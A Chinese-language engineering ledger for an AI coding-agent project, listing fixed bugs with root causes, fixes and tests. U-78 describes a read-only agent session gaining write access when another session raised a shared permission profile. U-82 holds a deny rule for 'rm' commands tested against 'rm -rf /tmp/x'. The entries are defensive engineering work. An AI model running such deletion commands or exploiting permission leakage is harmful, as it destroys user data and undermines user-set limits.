### `U-75` codewave-gateway 并发 toggle 后 stop 返回代理仍运行（GitHub #126）✅ 已修（2026-12-08）

**报障形态**：真实 Cordis 插件与设置行入口，`set(false)` 后并发 `set(true)` / `set(false)`；
两个 Promise 都 fulfilled，但 150ms 后 `/healthz` 仍 200，设置行最终意图与实际进程不一致。

**根因**：`start()` 与 `stop()` 分别维护 `starting` / `stopping`，没有共享操作队列或代次。
`start()` 在等健康时，`stop()` 可先清空 child 并返回；随后 start 仍把状态标成 running，
或并发重新拉起子进程。

**实现**：`start/stop` 共用一条串行操作队列；调用时立即记录 `enabled` 作为最后意图。
start 在探测端口、spawn 前、等健康返回后都复查意图；若已被 stop 覆盖，自行 TERM/KILL 收掉刚拉起的
子进程。stop 入队后负责最终杀 child 并回 idle；队列用成功/失败都继续的 settled 链，单次失败不毒化后续。

**判据与证据**：`packages/plugin-codewave-gateway/test/plugin.test.ts` 新增真实子进程并发判据：
① `set(true)+set(false)` 以最后 false 收敛，两个 Promise 完成后 `/healthz` 必停、行值为 false；
② `set(false)+set(true)` 以最后 true 收敛，`/healthz` 必起、行值为 true。
codewave 全套 40/40（连跑 3 次），README 同步，复盘见 `postmortem/0052`。

### `U-76` 桌面窗口槽装配失败未注销协议/释放 host（GitHub #125）✅ 已修（2026-12-08）

**报障形态**：真实 `造窗口槽()` 注入可观测 host 与抛错窗口工厂。工厂 reject 原始错误，
但 `host.dispose()` 调用 0 次、`protocol.unhandle('app')` 调用 0 次；失败窗口不可达，host/子进程/协议分区
handler 仍存活。

**根因**：`造窗口槽()` 在 `造host()` 与 `protocol.handle()` 之后直接构造 BrowserWindow，没有 try/finally；
窗口构造异常会跳过后续返回对象的 `dispose()`，因为那个对象还根本没创建。

**实现**：host 创建后把协议注册与开窗包进 `try/catch`。失败时 best-effort `unhandle('app')`
（仅当注册已尝试）并 `await host.dispose()`；清理自身抛错被吞掉，**原始装配错误优先抛出**。
协议注册本身抛错也走同一回滚，释放已创建 host。

**判据与证据**：`packages/desktop/test/window-slot.test.ts` 两条确定性判据：
① 造窗抛 `window construction failed` ⇒ 原错误 reject，disposed=1、unhandled=1；
② `protocol.handle` 抛错 ⇒ 原错误 reject，host 被释放。desktop 全套 136/136（连跑 3 次），
`spec/web-desktop-shell.md` AC-45 同步，复盘见 `postmortem/0053`。

### `U-77` 跨 TeamService 实例并发更新绕过任务 CAS（GitHub #124）✅ 已修（2026-12-08）

**报障形态**：两个 TeamService 绑定同一份 EventLog，各自维护写链；同一任务以相同 expectedRevision
并发 claim，两次都 fulfilled。日志写入两个 revision 2 的 `team/task`，第二个被 fold 拒收，实际只剩第一次。

**根因**：`serialize()` 只保护单实例 `writeChain`。同一日志上多实例时，各自能在对方 append 前读旧投影；
共享 annotator 只保证 append 顺序，不把 task 的读取、CAS 校验和 append 纳入同一事务。

**实现**：`serialize()` 只用 `withLogLock(log.file, fn)`，与 `EventLog.append` 共用按规范化路径
分键、可重入的写闸；删掉实例 `writeChain`，避免与外部已持锁调用互等。`makeAnnotator` 也从私有 promise
链改为同一把日志锁包住 `nextSeq+append`，统一全仓写入锁顺序，消除 annotator 与 TeamService 的反序死锁。

**判据与证据**：`packages/team/test/team-service-tasks.test.ts` 两实例共享 EventLog/annotator：
第一笔 append 被闸门卡住时，第二实例 claim 连 append 都进不来；放行后第二实例得到
`TEAM_TASK_STALE_REVISION`，日志只有一个 revision 2。另钉 team-panel 形状：外部持日志锁且另一任务
在等锁时，锁内 `sendMessage` 仍可重入完成。team 全套 351/351（连跑 3 次）；annotator/EventLog 43/43；
server team-panel/team 相关 58/58。`spec/agent-team-history.md` 留档，复盘见 `postmortem/0054`。

### `U-78` 并发会话切权限档串台，read-only 会话可被另一会话升档后写文件（GitHub #123）✅ 已修（2026-12-08）

**报障形态**：同一 Web 服务进程内 A/B 两个会话。A 保持 read-only 并停在 LLM 响应边界；B 调
`POST /session-profile` 升到 danger-full；放行 A 后，A 的 bash 工具调用被执行并写入工作区文件。
反向也可复现：B 降档后 A 的全权请求突然出现审批。

**根因**：`server.ts` 的 `effectiveProfile` 是进程级可变状态；`/session-profile` 写会话日志后还调用
全局 `set(profile)`；`/chat` 的 policy `getProfile` 闭包读到的是“最后切档的那个会话”，不是本请求的档。

**实现**：server 改用 `AsyncLocalStorage<PolicyProfile | undefined>` 保存**请求级**权限档；
`/chat` 恢复本会话日志后 `enterWith(会话档)`，`现档()` 读 `请求档 ?? 启动档`。`/session-profile`
只写 `policy/profile` 事件，不再修改任何进程级状态。工具装配仍按根缓存，policy 的 `getProfile`
在工具派发时从当前请求异步上下文取值。

**判据与证据**：`packages/server/test/session-profile.test.ts` 新增真实 HTTP 双会话正反对照：
A 在 LLM 边界暂停时 B 升到 danger-full 并发跑，B 的 bash 必须真写 `proof-b`；放行 A 后 A 的 bash
必须仍被 read-only 拦住、`proof-a` 不存在，且 A 日志没有 `policy/profile` 升档事件。
`packages/server/test/team-panel.test.ts` 钉住 `/team/wake` 接线顺序；`team-chat.test.ts` 另以真 HTTP
正反两臂验证唤醒成员确实继承会话档（只读不写、全权写）。server 全套 694/694（连跑 3 次），`spec/policy.md` 决策 9 同步，复盘见 `postmortem/0055`。

### `U-79` Web 对话页没有工作区切换入口（GitHub #122）✅ 已修（2026-12-08）

**报障形态**：服务端 `GET /workspaces`、`POST /workspace`、`POST /workspace/select` 都在，但浏览器
产品页只有桌面桥标题栏/空态 `EnvBar` 能切；对话页侧栏只能看到工作区分组，普通浏览器用户没有可发现的
工作区选择器。

**实现**：新增 `packages/web/src/components/WorkspacePicker.tsx`，挂在 Sidebar 品牌下方：
点击用 `GET /workspaces` 加载登记表，列出当前/目录不存在/其他工作区；点击可切换项调用
`POST /workspace`，成功经共享 `回到首页()` 回 `/`（装配按根重建并清旧 `?session=`）；失败把服务端原话显示在菜单外常驻 alert 且不跳转。
当前项、目录不存在、忙碌时禁用。桌面桥的“打开文件夹…”仍只作为额外入口，不影响浏览器可用性。

**判据与证据**：`packages/web/test/workspacePicker.test.ts`：
① SSR 浏览器渲染即有 `aria-label="切换工作区"` 按钮并显示当前工作区名；
② 菜单列出登记项、当前项 `aria-current`、目录不存在标记、409/越界错误原话可见；
③ `切换并回首页()` 成功才跳转且回 `/` 清旧 `?session=`；抛 409/越界时返回原话且不跳转；
④ 当前/目录不存在/忙碌禁用，点击守卫同源；⑤ 错误在菜单外 role=alert 常驻，失败时先收菜单避免被绝对定位菜单盖住；⑥ Sidebar 真渲染挂载 + 源码接线闸（onClick/外点/Escape/失败收菜单/守卫）；⑦ WorkspacePicker/EnvBar/TitleBar/Dock 四入口统一回首页清旧 session，接线闸显式含主入口 `await 切换并回首页(entry.root)` 与其唯一成功跳转；App 无引用 openFolder 已删。⑧ 加载失败经纯动作 `载入工作区()` 清旧列表/收菜单/返回原话；`WorkspacePickerView` 真渲染常驻 alert；`切换并回首页()` 行为判据钉默认导航。web 全套 398/398（连跑 3 次），`npm run build --workspace @daluo/web` 成功，
`spec/web-ui.md` 决策 75 同步，复盘见 `postmortem/0056`。

### `U-80` 远程 host 就绪可被挂起 /health 拖过 10s 截止（GitHub #121）✅ 已修（2026-12-08）

**报障形态**：ssh 隧道对面端口能接受 TCP，但 `/health` 永不回 HTTP。`造远程Host` 文档写 10s 就绪截止，
实际 `await fetch(/health)` 永不 settle；10.7s 后调用仍 pending，也没有收掉 ssh 子进程。

**根因**：`默认等就绪` 的循环只在每次 fetch 前后检查 `Date.now()`；单次 fetch 没有超时或 abort，
所以挂起请求会把整个 deadline 绕过去。

**实现**：每次 `/health` 探测创建 `AbortController`，超时取 `min(1s, 剩余总预算)`；超时后继续在剩余
预算内轮询，总截止照常生效。`造远程Host` 默认总预算 10s，失败路径 SIGKILL 隧道子进程。
导出 `等就绪(本地源, 总超时ms)` 并加 `就绪超时ms` 注入点，便于用短预算确定性验真。

**判据与证据**：`packages/desktop/test/remote-host.test.ts`：
① 真实 HTTP server 接受连接但永不响应 + fake ssh 子进程，`就绪超时ms=300` ⇒ 2s 内 reject、SIGKILL；
② 裸 `等就绪(源, 250)` 也不会被挂起 fetch 拖过总预算；③ `/health` 通过但 `/auth` 永不响应 ⇒ 同一总预算内失败、SIGKILL；④ 2xx/非 2xx 探测都取消响应体（不留未消费流）。desktop 全套 141/141（连跑 3 次），
`spec/web-desktop-shell.md` AC-46 同步，复盘见 `postmortem/0057`。

### `U-81` 并发 /chat 请求可绕过运行并发上限（GitHub #120）✅ 已修（2026-12-08）

**报障形态**：`DALUO_SERVE_MAX_CONCURRENT_RUNS=1`，两个 `POST /chat` 同时到达、mock LLM 延迟响应；
两条都 200 并各建会话日志，超限一倍。

**根因**：闸在读 body 前只读 `runs.list({status:'running'}).length`，而真正登记在后面的 `runs.start`；
两个请求都能在任一登记前看到空位，检查与占位不是原子的。

**实现**：`packages/server/src/concurrency.ts` 新增 `createRunAdmission(activeRuns, max)`：
同一同步临界区里计算「真实 running + 本闸 reserved」并 `reserved++` 占位；`/chat` 在读 body 前 acquire，
真正 `runs.start` 后立即 release 预留位（由真实 run 计数接管），所有 400/413/异常/正常返回路径都在
finally 释放。`max=0` 仍显式不限。

**判据与证据**：`packages/server/test/concurrency-gate.test.ts`：
① 两个 `/chat` 同时到达、上限 1 ⇒ running 恒 ≤1，恰好一个 200、一个 429 code，且被拒不建会话；
② 坏 JSON 400 早退后，下一条 `/chat` 仍能抢到槽（预留不泄漏）；
③ `createRunAdmission` 同步占位/满了拒/release 后再占。server 全套 697/697（连跑 3 次），
`spec/web-concurrency.md` 同步，复盘见 `postmortem/0058`。

### `U-82` policy check 忽略配置的 permission.rules（GitHub #119）✅ 已修（2026-12-08）

**报障形态**：隔离 XDG settings 写 `permission.rules: [{action:'deny',tool:'bash',prefix:'rm'}]`，
`daluo policy check "rm -rf /tmp/x" --profile danger-full` 仍答「放行」；真实会话会拒。

**根因**：`policy-check.ts` 构造 `createPolicy` 时只传 cwd/profile/skill roots，从未加载 settings，
也没把 `permission.rules` 传给 policy；文档“与真实会话同一份装配”与实现不符。

**实现**：通过 `globalSettingsFile(configHome ?? userConfigDir(env), { create:false })` +
`loadSettingsForProject(file,cwd)` 读与真实会话相同的用户/项目设置；用 `解析权限规则` 得到规则，
并把规则、`permission.readRoots`、`permission.readOnlyPrograms` 一并传给 `createPolicy`。
预检仍只读：不创建目录、不写设置；项目级 `permission.rules` 按既有作用域规则忽略。

**判据与证据**：`packages/cli/test/policy-check.test.ts` 两臂：
① 直接调用，settings deny `rm` ⇒ 危险档仍「拒绝」且理由含「命中你的权限规则」；
② 真 CLI 入口，隔离 `HOME`/`XDG_CONFIG_HOME` 后同一 settings 同样拒绝；③ 项目 `.env` 的档位生效；
④ `readOnlyPrograms` 与 `readRoots` 正负对照；⑤ 预检不创建 configHome/.daluo。CLI 全套 1934/1934
（连跑 3 次），`spec/policy-history.md` 留档，复盘见 `postmortem/0059`。

### `U-83` 并发 queue add 写坏会话日志（GitHub #118）✅ 已修（2026-12-08）

**报障形态**：同一会话 8 个 `daluo queue add` 进程并发，日志出现重复 seq（10 两次），
`queue ls` 进入 corrupt-session 路径，整份历史和待发项都不可读。

**根因**：每个 queue 进程只做 `liveWriterPid` 预检，然后各自 `EventLog.restore` 再 append；
预检与写入不是原子动作，多个进程都能看到“没有写者”，各自算同一个下一 seq。

**实现**：新增 `withEventLogWriteLock`（固定 fileLock→logLock 锁序）与 `appendEventLocked`（锁内 `nextSeq`+append），
所有直接写点统一走它；已持 log 锁时就地执行，避免 log→file 反转。queue、server 写路由与 TeamService 共用 file-lock；
锁内查 `liveWriterPid`，同 pid 仅 `runningLogs.has` 放行。Runner 仅在 claim 时持 file-lock，run 边界按 `userSeq-1` 锚定。
`queue ls` 拆到 `queue-view.ts`，走 `replayFile` 纯只读（残行不截断、不写 `.repairs`）。

**判据与证据**：`packages/cli/test/queue.test.ts` 真起 8 个 CLI 子进程并发 `queue add`：
日志必须可 restore、seq 无重复且连续、待发项=成功数；另钉 8 并发只读 `ls` 全 0。
`packages/server/test/queue.test.ts` 钉 CLI↔serve 并发、同进程 `/chat`↔`/queue`、Runner 启动窗口 409；
`packages/core/test/agent/agent-session.test.ts` 钉 runner 取号与 live queue 同锁、memory 只读 cwd；
`queue.test.ts` 钉 ls 残行不截断。CLI 1936/1936、server 700/700，
`spec/input-queue.md` 同步，复盘见 `postmortem/0060`。

### `U-84` auth/memory 对象 selector 冲突静默选 global（GitHub #117）✅ 已修（2026-12-11）

**报障形态**：`daluo auth grant --global --project /tmp/p` 输出“已授权 全局记忆”并退出 0；
`daluo memory grant --global --project` 同样静默写全局。脚本拼接 flags 时会改错作用域。

**根因**：两个入口各自按 `args.includes('--global')` 优先解析，selector 没有互斥校验；
未识别的 `--globale` / `--project=...` 被忽略后回落到 cwd。

**实现**：新增共享 `parseAuthorizationTarget` 顺序扫描；`--global | --project | --env` 至多一个，
支持 `--flag=value` 与分离写法；冲突/重复/缺值/未知选项/位置参数都返回 usage error（exit 42）。
project trim；memory 兼容入口拒绝 `--env`。两条入口先解析、后写，错误路径不碰账本。

**判据与证据**：auth 的冲突/重复/缺值/未知 flag/位置参数、memory 的冲突与 `--env` 拒绝均 42
且账本不变；`--project=value`、`--env=value`、trim、`--reason=...` 正向；auth/memory 各一条真 CLI
冲突用例。`memory show` 按所选作用域独立只读重开（目标损坏 fail loud、不建目录）；`memory maintain` 冲突/缺值 42 且 `--apply` 不写。
CLI 全套 1944/1944，`spec/authorization.md` 同步，复盘见 `postmortem/0061`。

### `U-85` auth/memory ls 拒绝帮助中声明的作用域参数（GitHub #115）✅ 已修（2026-12-11）

**报障形态**：帮助文本写 `daluo auth ls [--global|--project|--env]` / `daluo memory ls [--global|--project]`，
但两条 ls 分支对任何额外参数都回 42「不接受额外参数」，无法核对指定作用域的授权状态。

**根因**：ls 是“聚合总览”时代的实现，写死拒绝额外参数；grant/revoke 已有 selector，ls 没接同一解析器。

**实现**：两条 ls 都接 `parseAuthorizationTarget`。显式 selector 时：
auth 按 `authorizationKey` 严格过滤渲染行；memory 只渲染所选 memory 键；缺省仍保留原聚合总览。
`auth ls` 拒绝 `--reason`；冲突/重复/缺值/未知参数统一 42。

**判据与证据**：`auth ls --project/--global/--env` 只显示所选对象；`memory ls --project/--global`
不回混 global/项目；冲突/缺值/`--env` 拒绝均 42。CLI 全套 1948/1948，
`spec/authorization.md` 同步，复盘见 `postmortem/0062`。

### `U-86` protocol stream send 失败泄漏在飞请求与块队列（GitHub #110）✅ 已修（2026-12-11）

**报障形态**：`FramedClient.stream()` 在登记在飞请求后 `await t.send()`；send reject 直接把异常抛给调用方，
但在飞表和块队列都没收尾。底层迟到响应仍会命中旧回调，反复失败会积累资源。

**根因**：`在飞.set(id, …)` 与 `send` 之间没有失败回滚；只覆盖了对端 `fail/end` 的收尾，没有覆盖本端发送失败。

**实现**：捕获待办对象；send 失败时仅当 `在飞.get(id) === 待办` 才删除，并调用同一个 `中止(e)` 同时 reject
头部 Promise、结束块队列，最后把同一个错误抛给调用方。新增可选 `pendingCount?()` 诊断口。

**判据与证据**：`packages/protocol/test/client.test.ts`：send 失败后 pendingCount 回 0；手工投递同 id 的迟到
response_start/chunk/end 不再触发回调；后续请求正常完成；并发两请求中一条失败，另一条仍在飞并最终成功。
删除清理块、以及把 `delete(id)` 改成 `clear()` 的变异均立即红。protocol 41/41，
`spec/framed-transport-history.md` 留档，复盘见 `postmortem/0063`。

### `U-87` protocol base64 宽松解码静默截断（GitHub #111）✅ 已修（2026-12-11）

**报障形态**：`fromBase64('%%%')` 返回空字节，`fromBase64('YQ!!')` 返回 `a`；`decodeMessage` 的 body/data
只检查字符串类型，坏编码被静默交给上层。

**根因**：Node `Buffer.from(text,'base64')` 会忽略非法字符并接受不完整输入；协议层没有结构校验，
decode 入口也没有调用 fromBase64。

**实现**：`fromBase64` 先过 base64 结构正则（字母表、长度 4 倍数、padding 仅末尾 0–2 个），
再解码并重编码逐字比对（拦非规范长度/未清零尾位），失败抛 `MessageError`。
`decodeMessage` 的 `request.body` / `chunk.data` 走同一校验；空串仍合法。

**判据与证据**：`messages.test.ts` 合法集合（空串/标准 padding/全 0x00..0xff 往返）与非法集合
（非法字符、错 padding、非规范长度、尾位不合法）分开断言；坏 body/data 在 decode 入口即抛。
宽松实现变异让两条判据同时红。protocol 43/43，复盘见 `postmortem/0064`。

### `U-88` channel 处理失败仍被去重吞掉（GitHub #112）✅ 已修（2026-12-11）

**报障形态**：`ChannelRouter.dispatch()` 在开头调用 `DedupeWindow.seen()` 永久登记；绑定的 get/put、run、
adapter.send 任一步失败后，平台用同一 messageId 重投会得到 `duplicate`，消息永久无回复。

**根因**：去重被当成“收到即处理”，而平台投递语义是 at-least-once；失败路径没有撤销登记。

**实现**：`DedupeWindow` 增加 `forget(id)`（同时从淘汰顺序移除）；`dispatch` 把真正处理放进 try，
成功才保留登记，任一失败先 `forget` 再把原错误抛给调用方。在飞重复仍立即 `duplicate`。

**判据与证据**：`packages/channel/test/channel.test.ts` 让绑定写、run、reply send 依次失败；绑定/run 失败后重投重跑，
send 失败只重发已生成回复（run 不再重跑，绑定不再重写）；第四次成功，第五次才 `duplicate`。
成功去重、在飞去重、无 id/空串 id 不去重等既有判据全部保留；重发缓存上限 1000（超限回退重跑）。
channel 7/7，`spec/channel.md` 同步，复盘见 `postmortem/0065`。

### `U-89` cosmokit clone 丢失 TypedArray/DataView 视图语义（GitHub #113）✅ 已修（2026-12-11）

**报障形态**：`clone(new Uint8Array(buffer, 2, 3))` 返回 `ArrayBuffer`；DataView、Int16Array 等全部
丢失构造器、元素类型、byteOffset 与视图方法，调用方读取或调用 typed-array API 会出错。

**根因**：`ArrayBuffer.isView(source)` 分支执行 `source.buffer.slice(viewRange)`，返回的是**字节副本**，
不是同类型视图；只保留了内容，丢掉视图语义。

**实现**：先克隆**完整 backing buffer**，再用原构造器按原 `byteOffset` + `length` 重建 TypedArray；
DataView 按 `byteLength` 重建；Node Buffer 用非弃用的 `Buffer.from(buffer, offset, length)`；
SharedArrayBuffer 视图同样保留。ArrayBuffer 本身仍走原有 `slice(0)`。

**判据与证据**：`packages/cosmokit/test/types.test.ts` 覆盖 Uint8 子视图、Int16/Float64/Clamped/BigInt、
DataView、Buffer、SharedArrayBuffer；断言类型、byteOffset、length、值和 backing buffer 独立性。
5/5 通过，README 记录 fork 语义，复盘见 `postmortem/0066`。

### `U-90` `daluo tools --json` 被渠道长连接句柄拖住不退出（GitHub #114）✅ 已修（2026-12-11）

**报障形态**：真实 CLI `daluo tools --json` 已把完整 JSON 写到 stdout，但进程 15 秒后仍未退出，
被 `timeout` 杀掉；默认渠道插件启动的 SDK event-dispatch/WebSocket 句柄继续保活。

**根因**：`tools` 成功分支只 `return`，进程寿命由所有插件句柄决定；第三方 SDK 的 `close()` 不保证同步
清掉 event loop 的 interval/socket，插件 disposer 也无法兜底未知句柄。

**实现**：新增一次性命令的有界收尾：先手动触发一次 `beforeExit`（保留 #134 的延迟厂商日志语义），
再等 stdout/stderr 的 write 回调都完成，最后 `process.exit(0)`。失败仍按原退出码退出。
不改插件装载、工具目录或 JSON 合约。

**判据与证据**：`packages/cli/test/tools-stdout-e2e.test.ts` 用一个故意留 `setInterval` 且 disposer 空操作的插件，
断言 `tools --json` 10 秒内退出、stdout 完整可解析、包含插件工具；原 #134 延迟日志仍改道 stderr。
CLI 全量 1950/1950，`spec/tool-registry-history.md` 留档，复盘见 `postmortem/0067`。

### `U-91` 检查工作流随公开仓恢复 push/PR 触发 ✅ 已完成（2026-12-14）

**做了什么**：`.github/workflows/check.yml` 恢复 `npm ci → npm run build → npm run check`，触发面为
push（main/master）/ PR / 手动。job 跑的是与 pre-commit 完全相同的 `check` 链，不另立 CI 专用命令。

**为什么现在能恢复**：仓库主入口迁到公开的 `AZSs/daluo-open`，public 仓 Actions 免费；2026-09-21 与
2026-11-23 两次撤 CI 的「私有仓计费卡死、job 根本没启动」前提消失。历史与三条恢复出路留在
`spec/tech-stack.md`「CI（工作流）」节，本次按其中的「转 public」路线走通。

**判据与证据**：本地完整 `npm run check` 两次，最终 **9782 passed / 7 skipped、0 failed**；
workflow YAML 通过 `yaml-lint`。远端首次运行需等推送后由 Actions 产生。

### `U-92` `TODO.md` 纳入 tracked 体积预算 ✅ 已完成（2026-12-14）

**做了什么**：`scripts/tracked-budget.json` 新增 `TODO.md` 分项上限 448 KiB（实测 406 KiB）。
`TODO-archive/` 早有上限，但正在维护的本账本本身无界；现在超线只能归档已完成条目，不能上调。

**判据与证据**：`npm run check:tracked-budget` 绿；口径与「只降不升」规则写在
`spec/tracked-budget-scope.md` 的 2026-12-14 补记。

### `U-93` 两条负载敏感用例稳定化（mods 热重载 / task-wait）✅ 已完成（2026-12-14）

**报障形态**：完整 `npm run check`（6 worker）连续两轮各挂一条、单跑都恒绿：
1. `mods-hot-reload` 的「新增 two.tsx」偶发等不到，`等到` 3 秒耗尽（`fs.watch` 投递延迟）；
2. `task-wait` 的「首轮超时 ⇒ stopReason waiting」偶发拿到 `undefined`——后台 `sleep 0.3` 在负载高时
   先于第二轮 `task_wait` 结束，等待自然拿不到 timeout。

**实现**：①`mods-hot-reload.test.ts` 的 `等到` 缺省上限 3s → 8s（判据仍是「最终生效」，真不触发照样红）；
②`task-wait.test.ts` 的后台任务改成 `while [ ! -f READY ]; do sleep 0.05; done`，由测试写 `READY` 放行，
不再与 runner 的调度耗时赛跑。

**判据与证据**：两个文件各连跑 3 次全绿（4/4）。第三类墙钟判据（如 `budget-run-scope` 的 80% 预算阈值）
**不改代码**：它们是正确的时间语义，只是并行负载会放大误差 ⇒ 提交钩子与 CI 改用
`DALUO_TEST_MAX_WORKERS=1` 跑全量，用时间换确定性（与 `ee69b797` 的处置一致）。

### `U-94` 仓库主入口迁到公开 `AZSs/daluo-open` ✅ 已完成（2026-12-14）

**做了什么**：`origin` 从私有 `AZSs/daluo.git` 切到公开 `AZSs/daluo-open.git`；
`packages/cli` / `packages/core` 的 `repository` / `homepage` / `bugs` 同步指向公开仓；
`spec/web-desktop-shell.md` 与 history 里「源码继续私有」的口径改成「源码与 Releases 同在一个公开仓」。

**未决**：公开仓当前 `main` 是 2026-12-11 的单提交快照（`bc6735f`），本地 `master` 有 2,107 个提交，
两者**无共同祖先**。首次推送需要单独决定：force-push 用完整历史覆盖 `main`，还是推到新分支再切默认分支。
本次只改远端与元数据，未推送。
